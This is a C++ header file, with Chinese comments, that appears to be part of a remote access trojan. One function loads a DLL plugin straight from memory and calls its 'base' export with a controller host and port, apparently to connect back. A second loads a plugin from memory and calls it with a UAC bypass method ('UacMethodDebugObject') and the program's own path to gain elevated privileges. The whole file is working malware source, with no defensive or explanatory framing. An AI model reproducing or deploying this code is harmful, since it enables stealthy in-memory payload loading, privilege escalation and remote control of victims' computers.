#pragma once
#include"MemoryModule.h"
typedef BOOL(*MBASR)(char* lpszHost, UINT nPort);
typedef ULONG(*run)(_In_ UCM_METHOD Method, LPWSTR OptionalParameter);
DWORD WINAPI Loop_Plugin(LPVOID lparam)
{
	
	_MemDll_*			MemDll = (_MemDll_*)lparam;
	BOOL				bRet = FALSE;
	HMEMORYMODULE		hDll;							//拉伸后DLL地址
	
	//内存展开
	hDll = MemoryLoadLibrary(MemDll->lpDllBuf);
	delete[] MemDll->lpDllBuf;

	if (hDll)
	{
		//获取导出函数
		MBASR pfn = (MBASR)MemoryGetProcAddress(hDll, "base");
		if (pfn != NULL)
			bRet = pfn(MemDll->stConnectinfo.szHost, MemDll->stConnectinfo.nPort);
		//释放DLL
		MemoryFreeLibrary(hDll);
	}



	return TRUE;
}
DWORD WINAPI Loop_UACPlugin(LPVOID lparam)
{
	BOOL				bRet = FALSE;
	HMEMORYMODULE		hDll;							//拉伸后DLL地址

	//内存展开
	hDll = MemoryLoadLibrary(lparam);
	LocalFree(lparam);
	if (hDll)
	{
		WCHAR name[MAX_PATH] = {0};
		GetModuleFileNameW(0,name,MAX_PATH);
		//获取导出函数
		run pfn = (run)MemoryGetProcAddress(hDll, "run");

		if (pfn != NULL)
			pfn(UacMethodDebugObject,name);
		//释放DLL
		MemoryFreeLibrary(hDll);
	}
	return TRUE;
}